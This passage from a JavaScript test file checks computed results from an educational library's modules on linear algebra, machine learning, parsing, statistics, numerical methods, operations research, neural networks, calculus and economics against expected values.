}

// --- Linear Algebra ---
{
  // Linear Algebra
  const LQ = VCS.la, s = LQ.str;
  eq('Exact determinant and inverse', [s(LQ.det([[2, 1, 3], [0, -1, 4], [1, 2, 0]])), LQ.inverse([[2, 1], [5, 3]]).inv.map(r => r.map(s))], ['−9', [['3', '−1'], ['−5', '2']]]);
  const GF = VCS.gf;
  eq('Fields: Z6 no, Z7 yes; 3⁻¹ mod 13; 7⁻¹ mod 26', [GF.field(6).isField, GF.field(7).isField, GF.egcd(3, 13).inv, GF.egcd(7, 26).inv, GF.check(GF.structure('d3')).abelian], [false, true, 9, 15, false]);
  const VS = VCS.vsp, I3 = VS.independence(VS.PRESETS.three.vs);
  eq('Span/independence/coordinates', [I3.rank, I3.relation.map(s), VS.coords(VS.PRESETS.indep.vs, [5, 5]).c.map(s)], [2, ['−1', '−2', '1'], ['2', '1']]);
  const GE = VCS.ge, SU = GE.solve(GE.PRESETS.unique.A, GE.PRESETS.unique.b), SM = GE.solve(GE.PRESETS.many.A, GE.PRESETS.many.b), SN0 = GE.solve(GE.PRESETS.none.A, GE.PRESETS.none.b);
  eq('Gauss–Jordan: unique, line, none', [SU.particular.map(s), SM.particular.map(s), SM.nullBasis[0].map(s), SN0.kind], [['1', '2', '3'], ['4', '0', '1'], ['−2', '1', '0'], 'none']);
  const LM = VCS.lmap, an = LM.analyse(LM.PRESETS.rank1.M);
  eq('Rank-1 map: det, rank, kernel; reflection in basis', [an.det, an.rank, an.ker[0], LM.inBasis(LM.PRESETS.reflect.M).T], [0, 1, [-2, 1], [[1, 0], [0, -1]]]);
  const GSo = VCS.gs, LS = GSo.leastSquares(GSo.POINTS);
  eq('Least squares line and Legendre P2', [LS.c.map(s), GSo.polyStr(GSo.legendre(3).polys[2])], [['13/10', '9/10'], 'x² − 1/3']);
  const EG = VCS.eig;
  eq('Eigen: [[4,1],[2,3]] → 5, 2; A³; Markov steady state', [EG.eig2(EG.PRESETS.gen.M).values, EG.diagonalise(EG.PRESETS.gen.M).pow(3), EG.markov(EG.PRESETS.markov.M).steady], [[5, 2], [[86, 39], [78, 47]], [0.666667, 0.333333]]);
  eq('Defective shear and quadratic form', [EG.eig2(EG.PRESETS.shear.M).diagonalisable, EG.quadForm(EG.QF).values], [false, [6, 1]]);
  const OD = VCS.ode, xs = OD.solve(OD.PRESETS.saddle.A, [1, 0], 1);
  close('x′ = Ax saddle solution at t = 1', xs[0], 0.5 * Math.exp(3) + 0.5 * Math.exp(-1), 1e-5);
  eq('Classification and minimal polynomials', [OD.classify(OD.PRESETS.spiral.A).type, OD.classify(OD.PRESETS.saddle.A).type, OD.minimal(OD.M3.diag, [2, 3]).length, OD.minimal(OD.M3.def, [2, 3]).length], ['spiral', 'saddle', 2, 3]);
  const SV = VCS.svdp, S2 = SV.svd2(SV.PRESETS.a.A), LRk = SV.lowRank(SV.image());
  eq('SVD of [[3,0],[4,5]]', [S2.s, S2.rec], [[6.7082, 2.2361], [[3, 0], [4, 5]]]);
  close('Eckart–Young error equals Frobenius residual (k = 4)', LRk.fro(SV.image(), LRk.approx(4)), LRk.err(4), 1e-9);
}

// --- Machine Learning ---
{
  const BD = VCS.bdt, BB = BD.bayes(BD.DEF), TS = BD.test();
  eq('Bayes cut and error; screening PPV', [BB.cuts, BB.error, TS.tp, TS.fp, TS.ppv], [[1.5889], 0.093565, 18, 98, 0.155172]);
  const CV = VCS.cv, CS = CV.setup(), SEL = CV.select(CS), PT = CV.paired(CS, 3, 5);
  eq('CV picks degree 3; paired t-test', [SEL.rows.reduce((a, b) => (b.cv < a.cv ? b : a)).d, PT.t, PT.p], [3, 0.8246, 0.4309]);
  const BV = VCS.bv, SD = BV.sweepDegree(11);
  eq('Bias–variance totals; L1 corner vs L2', [SD.find(q => q.d === 3).total, SD.find(q => q.d === 11).total, BV.constrained('l1', 1).b, BV.constrained('l2', 1).b], [0.1215, 2.8394, [1, 0], [0.8599, 0.5105]]);
  const FE = VCS.fe, EN = FE.encode(2).stats;
  eq('Smoothed target encoding and ring threshold', [EN.Web.smooth, EN.App.smooth, EN.Store.smooth, FE.rings().threshold], [0.4286, 0.8333, 0.2, 1.6113]);
  const GD = VCS.gd, SC = GD.scaling();
  eq('GD steps raw vs standardised; OLS line', [SC.raw.steps, SC.std.steps, GD.ols(GD.lineData())], [1177, 4, { w: 1.8972, b: 1.102 }]);
  const GB = VCS.gb, BO = GB.boost(300, 0.3), AD = GB.ada(3).rounds;
  eq('Boosting F0, best round; AdaBoost alphas', [BO.f0, BO.best.m, AD.map(q => q.alpha)], [-0.185, 50, [0.5493, 0.5816, 0.7862]]);
  const IM = VCS.imb, CM = IM.compare();
  eq('Imbalance: baseline, plain, weighted recall', [CM.res.majority.acc, CM.res.majority.rec, CM.res.plain.rec, CM.res.weighted.rec, IM.sweep(CM.models.plain, CM.Q).best.t], [0.9091, 0, 0.65, 0.915, 0.38]);
  const SX = VCS.shapx, BG = SX.background(), SH = SX.shap(SX.APPLICANT, BG), LC = SX.linearCheck(SX.APPLICANT, BG);
  close('SHAP efficiency: base + Σφ = f(x)', SH.base + SH.phi.reduce((a, b) => a + b, 0), SX.model(SX.APPLICANT), 1e-9);
  eq('SHAP values; linear check φ = w(x − μ)', [SH.phi.map(SX.r4), LC.exact], [[0.7128, 1.1983, 1.479, 0.2521], LC.formula]);
  eq('Shapley toy game', [SX.TOY.phiA + SX.TOY.phiB, SX.TOY.v.AB], [40, 40]);
}

// --- Programming Languages ---
{
  const X = VCS.lex, P = X.PRESETS.abb, NF = X.thompson(P.re), DF = X.subset(NF), MN = X.minimise(DF);
  eq('regex (a|b)*abb: NFA/DFA/min states, babb accepted', [NF.n, DF.states.length, MN.groups.length, !!X.runDFA(DF, 'babb').accept], [11, 5, 4, true]);
  const CF = VCS.cfg, amb = CF.parseAll(CF.G.ambiguous, CF.tokens('i+i*i'));
  eq('ambiguous i+i*i: 2 trees (14, 20); i*i+i*i has 5; reduction keeps 7 rules', [amb.length, amb.map(t => CF.evaluate(t, [2, 3, 4, 5])).sort((a, b) => a - b), CF.parseAll(CF.G.ambiguous, CF.tokens('i*i+i*i')).length, CF.reduce(CF.REDUCE).r2.length], [2, [14, 20], 5, 7]);
  const LE = VCS.ll1.pipeline('expr'), LS = VCS.ll1.pipeline('stmt');
  eq('LL(1): expr conflicts fixed, 17-step parse; dangling else', [LE.S0.conflicts.length > 0, LE.S.conflicts.length, LE.run.ok, LE.run.trace.length, LS.S0.conflicts.map(c => c.A + ',' + c.t), LS.S.conflicts.map(c => c.A + ',' + c.t)], [true, 0, true, 17, ['S,if'], ["S',else"]]);
  const RD = VCS.rd, RA = RD.run(RD.SAMPLE);
  eq('recursive descent: 16 calls vs 28 LL(1), depth 8', [RA.calls, RD.llCalls(RD.SAMPLE), RA.depth, !RD.run(RD.BAD).ok], [16, 28, 8, true]);
  const AC = VCS.astc, AB = AC.build(AC.SAMPLE);
  eq('AST 11 vs derivation tree 38 nodes, value −28', [AC.count(AB.ast), AC.count(AB.dt), AC.evaluate(AB.ast).v, AC.postfix(AB.ast).join(' ')], [11, 38, -28, 'a b − c d e + 2 ^ * −']);
  const AT = VCS.attr.analyse('1101.01');
  eq('attribute grammar 1101.01 = 13.25; data flow 31 vs lazy 27', [AT.value, AT.F.evals, AT.Z.evals, VCS.attr.analyse('1.0001').value], [13.25, 31, 27, 1.0625]);
  const RP = VCS.rpal, FP = RP.pipeline(RP.PROGRAMS.fact);
  eq('RPAL factorial: rewrites, 6 δ, prints 120, 14 environments', [FP.steps.map(s => s.rule), FP.deltas.length, FP.run.out, FP.run.envs], [['function_form', 'rec', 'let'], 6, ['120'], 14]);
  eq('RPAL and/within/@/tuple programs', ['and', 'within', 'at', 'where', 'tuple'].map(k => RP.show(RP.pipeline(RP.PROGRAMS[k]).run.result)), ['25', '50', '6', '25', '8']);
}

// --- Software Engineering ---
{
  const Q = VCS.reqe, RP = Q.plan(40);
  eq('requirements: Musts 21 pts; greedy 59 vs optimal 60; untested R3 R8 R9 R12', [RP.mustPts, RP.gVal, RP.oVal, Q.trace().uncovered], [21, 59, 60, ['R3', 'R8', 'R9', 'R12']]);
  const U = VCS.uml, FS = U.runFSM(U.EVENTS);
  eq('UML ticket state machine ends Expired with 2 rejections; activity 11 ticks', [FS.final, FS.rejected, U.runActivity().steps], ['Expired', 2, 11]);
  const Ar = VCS.arch;
  close('architecture: monolith 78.15 ms, micro 87 ms', Ar.latency('mono').total + Ar.latency('micro').total, 165.15, 1e-9);
  close('availability: micro series, 2 replicas', Ar.availability('micro').A + Ar.availability('micro', 2).A, 0.992520474514497 + 0.9994850075629684, 1e-12);
  eq('scaling 400 req/s: monolith 24 GB vs micro 5.5 GB; cycle found', [Ar.scaling(400).monoMem, Ar.scaling(400).microMem, Ar.coupling().cycle.length], [24, 5.5, 5]);
  const ST = VCS.stest, B = ST.evaluate('Boundaries'), Pt = ST.evaluate('Partitions');
  eq('testing: V(G)=6; boundary suite 100%/100%/100%; partitions 90% branches', [ST.vg(), B.stmt, B.branch, B.score, Pt.branch], [6, 1, 1, 1, 0.9]);
  const DV = VCS.devops, DM = DV.dora();
  eq('DevOps: 26-min pipeline; impacts big-bang/rolling/blue-green/canary', [DV.STAGES.reduce((a, s) => a + s[1], 0), ['Big-bang', 'Rolling', 'Blue-green', 'Canary'].map(n => DV.release(n).impact), DM.cd.deploys, DV.plan().destroy], [26, [6240, 48, 240, 16], 80, 1]);
  const CE = VCS.cost.pipelineEst();
  eq('cost: UFP 205, FP 221.4, 11.73 KLOC, combined 33.9 PM', [CE.F.ufp, CE.F.fp, CE.kloc, CE.Cb.E], [205, 221.4, 11.73, 33.9]);
  close('basic COCOMO organic 10 KLOC', VCS.cost.cocomo(10).E, 26.9, 1e-9);
  const SC = VCS.pmsched.cpm();
  eq('CPM: 18 weeks, critical ABDFGH, float C3 E3 I10', [SC.T, SC.crit.join(''), SC.R.C.float, SC.R.E.float, SC.R.I.float], [18, 'ABDFGH', 3, 3, 10]);
}

// --- Statistics ---
{
  const DD = VCS.ddist;
  close('geometric pmf, negbin pmf, hypergeometric P(0)', DD.PMF.geom(3, 0.1) + DD.PMF.negbin(20, 3, 0.1) + DD.PMF.hyper(0, 50, 6, 10), 0.081 + 0.028512 + 0.241474, 1e-3);
  close('hypergeometric variance with FPC', DD.MOM.hyper(50, 6, 10)[1], 1.056 * 40 / 49, 1e-9);
  close('Gamma(3,2) P(T ≤ 1)', VCS.cdist.CDF.gamma(1, 3, 2), 1 - Math.exp(-2) * (1 + 2 + 2), 1e-9);
  const CI = VCS.ci.meanCI(VCS.ci.SAMPLE), VI = VCS.ci.varCI(VCS.ci.SAMPLE);
  eq('t interval and variance interval', [+CI.lo.toFixed(2), +CI.hi.toFixed(2), +VI.lo.toFixed(2), +VI.hi.toFixed(2)], [22.46, 27.51, 7.92, 45.51]);
  const CX = VCS.chisq.independence();
  eq('chi-square association: X², df, V', [+CX.X2.toFixed(3), CX.df, +CX.V.toFixed(3)], [21.506, 4, 0.189]);
  eq('GOF uniform X² and Poisson df', [+VCS.chisq.gofUniform().X2.toFixed(2), VCS.chisq.gofPoisson().df], [10.87, 4]);
  const RF = VCS.reginf.fit();
  eq('regression: b1, b0, R², F = t²', [+RF.b1.toFixed(4), +RF.b0.toFixed(4), +RF.R2.toFixed(4), Math.abs(RF.F - RF.t * RF.t) < 1e-6], [2.5819, 3.8931, 0.9808, true]);
}

// --- Theory of Computing ---
{
  const FA = VCS.fa, MN = FA.minimise(FA.RED);
  eq('product 6 states; RED minimises to 3 in 2 rounds', [FA.product(FA.EVEN0, FA.END01).states.length, MN.min.states.length, MN.rounds.length, FA.run(MN.min, '1001').accept], [6, 3, 2, true]);
  const PD = VCS.pda;
  eq('PDA: aⁿbⁿ, palindromes, grammar PDA', [PD.search(PD.PDAS.anbn, 'aaabbb').accepted, PD.search(PD.PDAS.anbn, 'aabbb').accepted, PD.search(PD.PDAS.pal, 'abba').accepted, PD.search(PD.PDAS.pal, 'aba').accepted, PD.search(PD.cfgToPda(), 'abbba', 3000).accepted], [true, false, true, false, true]);
  const CF = VCS.cnf, CE = CF.toCNF(CF.GRAMMARS.expr);
  eq('CNF 26 rules; CYK a+a*a yes, a+*a no', [CE.rules.length, CF.cyk(CE, 'a+a*a').ok, CF.cyk(CE, 'a+*a').ok, CF.cyk(CE, '(a+a)*a').ok], [26, true, false, true]);
  const TM = VCS.tm;
  eq('TM: 1011+1, 3+2, aabbcc in 23 steps', [TM.run(TM.TMS.inc).out, TM.run(TM.TMS.add).out, TM.run(TM.TMS.abc).steps, TM.run(TM.TMS.abc, 'aabbbcc').accepted], ['1100', '11111', 23, false]);
  const CN = VCS.decide.census(60);
  eq('2-state TM census and BB(2)', [CN.total, CN.halt, CN.loop, CN.unknown, CN.best.steps, CN.bestOnes.ones], [20736, 9784, 430, 10522, 6, 4]);
}

// --- Sport, sustainability & strategy ---
{
  const SE = VCS.sevent, B = SE.footprint(SE.SCEN.baseline), A = SE.footprint(SE.SCEN.all);
  eq('event footprint baseline/all, lock-in payback', [+B.total.toFixed(1), +A.total.toFixed(1), +SE.lockIn().cross.toFixed(2), SE.lockIn().saved], [574.3, 490.5, 3.33, 44000]);
  const SP = VCS.splan, R = SP.score();
  eq('strategy ranking, sensitivity switch, volunteer pools', [R[0].n, +R[0].total.toFixed(2), +SP.sensitivity(0).switches[0].at.toFixed(2), Math.round(SP.volunteers(8, 400, 150, 0.55).steady), Math.round(SP.volunteers(8, 400, 150, 0.75).steady)], ['Women in leadership initiative', 7.65, 0.56, 333, 600]);
}

// --- Numerical methods ---
{
  const R = VCS.roots, L = VCS.linsys, S = VCS.spline, I = VCS.ivp, B = VCS.bvp, O = VCS.numopt, F = L.lu();
  close('root of the test function', R.ROOT, 2.0945514815, 1e-9);
  eq('bisection 34 steps, Newton 6', [R.bisection().length, R.newton().length - 1], [34, 6]);
  eq('LU solve x = (1, -2, 3)', L.solveLU(F.L, F.U, L.B0).x.map(v => +v.toFixed(10)), [1, -2, 3]);
  eq('Jacobi / Gauss-Seidel / SOR(1.1) iterations', [L.iterate('jacobi').length - 1, L.iterate('gs').length - 1, L.iterate('sor', L.A0, L.B0, 1.1).length - 1], [154, 22, 18]);
  close('ill-conditioned kappa', L.conditioning().kappa, 4004, 0.01);
  close('natural spline c1', S.spline(S.EX1.xs, S.EX1.ys).seg[1].c, 0.75, 1e-12);
  close('Euler final error h = 0.2', Math.max(...I.solve('euler').err), 0.440, 0.001);
  close('BVP linear shooting k', B.linearShooting().k, 0.917621, 1e-6);
  close('BVP finite differences max error', Math.max(...B.finiteDiff().err), 4.55e-5, 1e-6);
  close('BVP nonlinear slope', B.nonlinearShooting().best.t, -14, 1e-4);
  close('golden-section maximiser', O.golden().x, 1.3447510454, 1e-4);
  close('Newton 1-D maximiser', O.XSTAR, 1.3447510454, 1e-9);
  eq('steepest ascent 17 line searches; first step to (2, 2)', [O.steepest().length - 1, O.steepest()[1].p.map(v => +v.toFixed(10))], [17, [2, 2]]);
  close('2-D peak value 192/23', O.FSTAR, 192 / 23, 1e-12);
  close('fixed-step limit 2/|lambda max|', 2 / Math.abs(O.eig[1]), 0.4164, 1e-3);
}

// --- Operations research ---
{
  const O = VCS.or, SX = VCS.simplexEx, IPX = VCS.ipEx, TX = VCS.transportEx, AX = VCS.assignEx, FX = VCS.flowEx;
  const paint = O.simplex(SX.PAINT, 'bigM');
  eq('paint mix optimum (3, 1.5), z = 21, 2 pivots', [paint.x.map(v => +v.toFixed(9)), +paint.Z.toFixed(9), paint.phases[0].steps.length - 1], [[3, 1.5], 21, 2]);
  const bm = O.simplex(SX.MIXED, 'bigM'), tp = O.simplex(SX.MIXED, 'twoPhase');
  eq('Big-M = two-phase: (2/5, 9/5), z = 17/5', [bm.x.map(O.frac), O.frac(bm.Z), tp.x.map(O.frac), O.frac(tp.Z)], [['2/5', '9/5'], '17/5', ['2/5', '9/5'], '17/5']);
  eq('Big-M initial z-row for x1 is -7M + 4', O.fmtP(bm.phases[0].steps[0].r[0]), '−7M + 4');
  const ds = O.simplex(SX.DUALEX, 'dual');
  eq('dual simplex (3/5, 6/5), z = 21/5, 2 pivots', [ds.x.map(O.frac), O.frac(ds.Z), ds.phases[0].steps.length - 1], [['3/5', '6/5'], '21/5', 2]);
  eq('special cases detected', ['unbounded', 'infeasible'].map(k => O.simplex(SX.SPECIAL[k], 'bigM').status).concat([O.simplex(SX.SPECIAL.infeasible, 'twoPhase').status]), ['unbounded', 'infeasible', 'infeasible']);
  const se = O.sensitivity(SX.PAINT), du = O.simplex(O.dualOf(SX.PAINT), 'bigM');
  eq('shadow prices = dual optimum (3/4, 1/2, 0, 0), w = 21', [se.shadow.map(O.frac), du.x.map(O.frac), O.frac(du.Z)], [['3/4', '1/2', '0', '0'], ['3/4', '1/2', '0', '0'], '21']);
  eq('RHS ranges b1 [20, 36], b2 [4, 20/3]', se.rhsRange.slice(0, 2).map(q => [O.frac(q.lo), O.frac(q.hi)]), [['20', '36'], ['4', '20/3']]);
  eq('cost ranges c1 [2, 6], c2 [10/3, 10]', se.costRange.map(q => [O.frac(q.lo), O.frac(q.hi)]), [['2', '6'], ['10/3', '10']]);
  const r1 = O.reoptimise(SX.PAINT, { b: [24, 3, 1, 2] }), r2 = O.reoptimise(SX.PAINT, { c: [6.5, 4] });
  eq('re-optimise: b2 = 3 → dual simplex (3, 0) z 15; c1 = 6.5 → primal (4, 0) z 26', [r1.method, r1.x.map(O.frac), O.frac(r1.Z), r2.method, r2.x.map(O.frac), O.frac(r2.Z)], ['dual', ['3', '0'], '15', 'primal', ['4', '0'], '26']);
  close('new primer reduced cost -0.5', VCS.duality.price([2, 1, 0, 0], 2.5, se.shadow), -0.5, 1e-12);
  const bb = O.branchBound(IPX.IP), best = IPX.lattice().reduce((a, p) => (p[2] > a[2] ? p : a));
  eq('branch and bound (0, 5), z = 40 in 9 nodes = brute force', [bb.best.x.map(v => Math.round(v)), Math.round(bb.best.Z), bb.nodes.length, best], [[0, 5], 40, 9, [0, 5, 40]]);
  const cap = O.branchBound(IPX.CAP); eq('capital budgeting (1, 1, 0, 0), NPV 14', [cap.best.x.map(v => Math.round(v)), Math.round(cap.best.Z)], [[1, 1, 0, 0], 14]);
  const T = O.balance(TX.TP), nw = O.initial(T, 'nwc'), lc = O.initial(T, 'lcm'), va = O.initial(T, 'vam'), md = O.modi(T, nw.X);
  eq('transportation NWC 520, least cost 475, VAM 475, MODI 435', [nw.cost, lc.cost, va.cost, md.cost, md.its.length - 1], [520, 475, 475, 435, 2]);
  eq('MODI first entering cell (3,1) with delta -9, theta 5', [md.its[0].enter, md.its[0].delta[2][0], md.its[0].theta], [[2, 0], -9, 5]);
  const TS = O.balance(TX.TS); eq('transshipment cost 2450', O.modi(TS, O.initial(TS, 'vam').X).cost, 2450);
  const h = O.hungarian(AX.COST); eq('Hungarian 49 = brute force, 2 adjustments', [h.cost, AX.brute(AX.COST), h.steps.filter(s => s.k === 'adjust').length, h.match], [49, 49, 2, [3, 0, 1, 2]]);
  eq('Hungarian maximisation 359 = brute force', [O.hungarian(AX.PROFIT, true).cost, AX.brute(AX.PROFIT, true)], [359, 359]);
  const sq = AX.UNBAL.concat([[0, 0, 0, 0]]); eq('unbalanced assignment 23', [O.hungarian(sq).cost, AX.brute(sq)], [23, 23]);
  const mf = O.maxFlow(FX.NET); let minCut = Infinity;
  for (let m = 0; m < 16; m++) { const S = [1, ...[0, 1, 2, 3].map(k => (m >> k) & 1), 0]; minCut = Math.min(minCut, FX.NET.edges.filter(([a, b]) => S[a] && !S[b]).reduce((x, e) => x + e[2], 0)); }
  eq('max flow 19 = min cut 19 = brute-force cut; 4 paths', [mf.total, mf.cutCap, minCut, mf.steps.length - 1], [19, 19, 19, 4]);
  eq('diamond: reverse edge reaches 2; matching 3', [FX.augmentPaths(FX.DIAMOND, [[0, 1, 2, 3], [0, 2, 1, 3]]).reduce((x, s) => x + s.push, 0), O.maxFlow(FX.MATCH).total], [2, 3]);
}

// --- Deep neural networks ---
{
  const B = VCS.backprop, r = B.backward(B.NET, B.X, B.T), N1 = B.step(B.NET);
  close('2-2-2 network error 0.298371109', r.E, 0.298371109, 1e-9);
  close('w(h1→o1) after one step 0.35891648', N1.W[1][0][0], 0.35891648, 1e-8);
  close('w(x1→h1) after one step 0.149780716', N1.W[0][0][0], 0.149780716, 1e-9);
  close('gradient check matches backprop', B.gradCheck(0, 0, 0), r.gW[0][0][0], 1e-9);
  eq('1-D conv module gradients', [B.conv1d().dw.map(v => +v.toFixed(10)), B.conv1d().dx.map(v => +v.toFixed(10))], [[-0.7, 1.1], [0.1, -0.4, 0.45, -0.1]]);
  const Rg = VCS.overfit, Dd = Rg.data(), w9 = Rg.ridge(Dd.tr, 9, 0), w9r = Rg.ridge(Dd.tr, 9, 0.01);
  eq('degree 9 overfits; L2 fixes it (validation RMSE)', [+Rg.rmse(w9, Dd.tr).toFixed(3), +Rg.rmse(w9, Dd.va).toFixed(3), +Rg.rmse(w9r, Dd.va).toFixed(3)], [0.029, 0.662, 0.354]);
  eq('early stopping epoch 149', Rg.trainNet(Dd).best.ep, 149);
  eq('dropout test weights (0.21, 0.20)', Rg.testWeights([0.7, 0.4], [0.3, 0.5]).map(v => +v.toFixed(10)), [0.21, 0.2]);
  close('softmax cross-entropy −ln 0.659', -Math.log(Rg.softmax([2, 1, 0.1])[0]), 0.4170300, 1e-6);
  const Tr = VCS.train, bn = Tr.batchNorm();
  eq('batch norm (4, 8, 6, 2), γ = 2, β = 1', bn.y.map(v => +v.toFixed(3)), [0.106, 3.683, 1.894, -1.683]);
  eq('N(0,1) tanh saturates; BN rescues', [+(Tr.layerStats('large', 'tanh')[9].sat).toFixed(2), +(Tr.layerStats('large', 'tanh', true)[9].sat).toFixed(3)], [0.72, 0.003]);
  const S = Tr.search(); eq('random search beats a 3 × 3 grid', [S.distinctGrid, S.distinctRnd, S.bestRnd[2] > S.bestGrid[2]], [3, 9, true]);
  const Ar = VCS.cnnArch;
  eq('LeNet / AlexNet / VGG-16 / ResNet-18 parameters', [Ar.total(Ar.lenet()), Ar.total(Ar.alexnet()), Ar.total(Ar.vgg16()), Ar.total(Ar.resnet18())], [61706, 61100840, 138357544, 11689512]);
  eq('Inception 5×5 branch MACs naive vs bottleneck', [Ar.inception().five.naive.m, Ar.inception().five.reduced.m], [120422400, 12443648]);
  eq('AlexNet conv1 output 55; RF of three 3×3 = 7', [Ar.outSize(224, 11, 2, 4), Ar.receptive(3)], [55, 7]);
  const Rn = VCS.rnn, w1 = Rn.tok(Rn.S1), w2 = Rn.tok(Rn.S2);
  eq('bag of vectors identical for both orders', +Rn.bag(w1).toFixed(6) === +Rn.bag(w2).toFixed(6), true);
  eq('GRU: negative vs positive verdicts; gates at "bad"', [+Rn.gru(w1).slice(-1)[0].h.toFixed(2), +Rn.gru(w2).slice(-1)[0].h.toFixed(2), +Rn.gru(w1)[8].z.toFixed(2), +Rn.gru(w1)[4].r.toFixed(2)], [-0.81, 0.62, 0.88, 0.12]);
  eq('memory after 30 steps: RNN fades, LSTM keeps', [Rn.memory('rnn')[30] < 1e-3, Rn.memory('lstm')[30] > 0.05], [true, true]);
  const Dt = VCS.det, nk = Dt.nms();
  eq('NMS 10 → 6 boxes; mAP raw 0.92 → 1.00', [nk.keep.length, +Dt.mAP(Dt.DET).map.toFixed(2), +Dt.mAP(nk.keep).map.toFixed(2)], [6, 0.92, 1]);
  close('IoU of two person boxes', Dt.iou(Dt.DET[0].b, Dt.DET[1].b), 18000 / 26400, 1e-12);
  const m = Dt.metrics(18, 50, 2, 930); eq('screening metrics', [m.acc, +m.P.toFixed(3), m.R, +m.F1.toFixed(3)], [0.948, 0.265, 0.9, 0.409]);
}

// --- Vector calculus and complex analysis ---
{
  const Cv = VCS.curves, H = Cv.frame(Cv.CURVES.helix.r, 1), cu = Cv.frame(Cv.CURVES.cubic.r, 0);
  eq('helix speed 5, κ = 3/25, τ = 4/25', [+H.speed.toFixed(5), +H.kappa.toFixed(6), +H.tau.toFixed(6)], [5, 0.12, 0.16]);
  close('helix length of one turn = 10π', Cv.arcLength(Cv.CURVES.helix.r, 0, 2 * Math.PI), 10 * Math.PI, 1e-5);
  eq('twisted cubic at 0: κ = 2, τ = 3', [+cu.kappa.toFixed(6), +cu.tau.toFixed(6)], [2, 3]);
  const Mi = VCS.mint;
  eq('double integrals: 18, 1/12 both orders, polar, dome, ball, cone, Jacobian', [+Mi.riemann(Mi.EX.rect.f, 0, 2, 0, 3, 400).toFixed(3), +Mi.typeI().toFixed(6), +Mi.typeII().toFixed(6), +(Mi.paraboloid() / Math.PI).toFixed(6), +(Mi.ballMass() / Math.PI).toFixed(4), +Mi.cone().toFixed(4), +Mi.jacobian().toFixed(8)], [18, 0.083333, 0.083333, 8, 25.6, 4.9075, 4]);
  close('centroid x̄ = 9/20', Mi.centroid().xbar, 0.45, 1e-3);
  const Li = VCS.lineint, P = Li.PATHS;
  eq('(−y, x) work 0, 1/3, 1; gradient field 1, 1, 1', ['line', 'parab', 'axes'].flatMap(k => [+Li.work(Li.FIELDS.rot.F, P[k]).toFixed(6), +Li.work(Li.FIELDS.grad.F, P[k]).toFixed(6)]), [0, 1, 0.333333, 1, 1, 1]);
  const g = Li.green(); eq('Green: 2π circle, 1/2 square, ellipse 6π', [+(g.circ / Math.PI).toFixed(6), +g.sq.toFixed(6), +(g.ell / Math.PI).toFixed(6)], [2, 0.5, 6]);
  const Sf = VCS.surf, cf = Sf.cubeFaces(), st = Sf.stokes();
  close('dish area π(5√5 − 1)/6', Sf.area(Sf.SURF.parab), Math.PI * (5 * Math.sqrt(5) - 1) / 6, 1e-6);
  close('flux of (x, y, z) through sphere radius 2 = 32π', Sf.flux(Sf.SURF.sphere(2), Sf.Fradial), 32 * Math.PI, 1e-4);
  eq('divergence theorem on the cube: 3 = 3', [+cf.total.toFixed(6), +cf.vol.toFixed(6)], [3, 3]);
  eq('Stokes: rim = hemisphere = cap = 2π', [st.line, st.hemi, st.cap].map(v => +(v / Math.PI).toFixed(5)), [2, 2, 2]);
  const Cf = VCS.cfun, Cz = VCS.calc.C;
  eq('Cauchy–Riemann: z², eᶻ, 1/z, sin z pass; z̄, |z|² fail', ['sq', 'exp', 'inv', 'sin', 'conj', 'abs2'].map(k => Cf.cauchyRiemann(Cf.FUN[k].f, 1, 0.5).ok), [true, true, true, true, false, false]);
  close('principal iⁱ = e^{−π/2}', Cf.powP([0, 1], [0, 1])[0], Math.exp(-Math.PI / 2), 1e-12);
  close('|sin(1 + 2i)|² = sin²1 + sinh²2', Cz.abs(Cz.sin([1, 2])) ** 2, Math.sin(1) ** 2 + Math.sinh(2) ** 2, 1e-12);
  const Ci = VCS.cint;
  eq('∮ zⁿ: only n = −1 gives 2πi', Ci.powers().map(([n, v]) => [n, +v[0].toFixed(8) + 0, +(v[1] / Math.PI).toFixed(8) + 0]), [[-3, 0, 0], [-2, 0, 0], [-1, 0, 2], [0, 0, 0], [1, 0, 0], [2, 0, 0]]);
  close('Cauchy formula e^{z₀} at z₀ = 1', Ci.cif(Cz.exp, [1, 0])[0], Math.E, 1e-9);
  eq('Laurent coefficients match formulas', [[0, 0.5, 0], [2, 0.5, 0], [-1, 1.5, 1], [1, 1.5, 1], [-3, 3, 2]].map(([n, r, reg]) => Math.abs(Ci.laurentNumeric(n, r)[0] - Ci.laurentExact(n, reg)) < 1e-8), [true, true, true, true, true]);
  const Rs = VCS.residue;
  eq('residues by tiny contour', ['removable', 'pole2', 'double', 'essential', 'cot'].map(k => +Rs.residueNumeric(Rs.EX[k].f, Rs.EX[k].z0, Rs.EX[k].r)[0].toFixed(6) + 0), [0, 0, 1, 1, 1]);
  close('residue theorem ∮ = 2πi', Rs.rtContour()[1], 2 * Math.PI, 1e-6);
  eq('real integrals by residues = Simpson', ['trig', 'rat', 'quart', 'four'].map(k => Math.abs(Rs.REAL[k].numeric() - Rs.REAL[k].exact) < 1e-4), [true, true, true, true]);
}

// --- Business economics and accounting ---
{
  const Ec = VCS.econ, pf = Ec.profits();
  eq('sweet shop: explicit 610 000, implicit 280 000, accounting 390 000, economic 110 000', [pf.explicit, pf.implicit, pf.accounting, pf.economic], [610000, 280000, 390000, 110000]);
  eq('PPF classification and comparative advantage', [Ec.classify(40, 40), Ec.classify(60, 64), Ec.classify(90, 60), Ec.comparative().ocA.shirt, Ec.comparative().ocB.shirt], ['inefficient', 'efficient', 'unattainable', 0.5, 1]);
  const Mk = VCS.market, e = Mk.equilibrium(), fl = Mk.control(80), tx = Mk.equilibrium(Mk.M0, 0, 20);
  eq('market: fit, equilibrium 160 at 60, CS = PS = 3 200', [Mk.M0.a, Mk.M0.b, Mk.M0.c, Mk.M0.d, e.Q, e.P, e.CS, e.PS], [100, 0.25, 20, 0.25, 160, 60, 3200, 3200]);
  eq('support price 80: surplus 160, DWL 1 600; tax 20: Q 120, 70/50, revenue 2 400', [fl.gap, fl.DWL, tx.Q, tx.Pc, tx.Pp, tx.rev], [160, 1600, 120, 70, 50, 2400]);
  eq('PED −1.5 at 60; TR max 10 000 at 50', [Mk.ped(60), Mk.tr(50)], [-1.5, 10000]);
  const Co = VCS.costs, kp = Co.keyPoints();
  eq('cost minima: MC 6.67, AVC 10 (=10), MP peak 10, AP peak 15', [+kp.minMC.toFixed(2), +kp.minAVC.toFixed(3), +Co.AVC(kp.minAVC).toFixed(4), +kp.maxMP.toFixed(3), +kp.maxAP.toFixed(3)], [6.67, 10, 10, 10, 15]);
  eq('break-even 54.8 units, profit 556 500 at 500; 80 % learning unit 8 = 51.2', [Co.breakEven(), Co.profit(500), +Co.learning(8).toFixed(6)], [54.8, 556500, 51.2]);
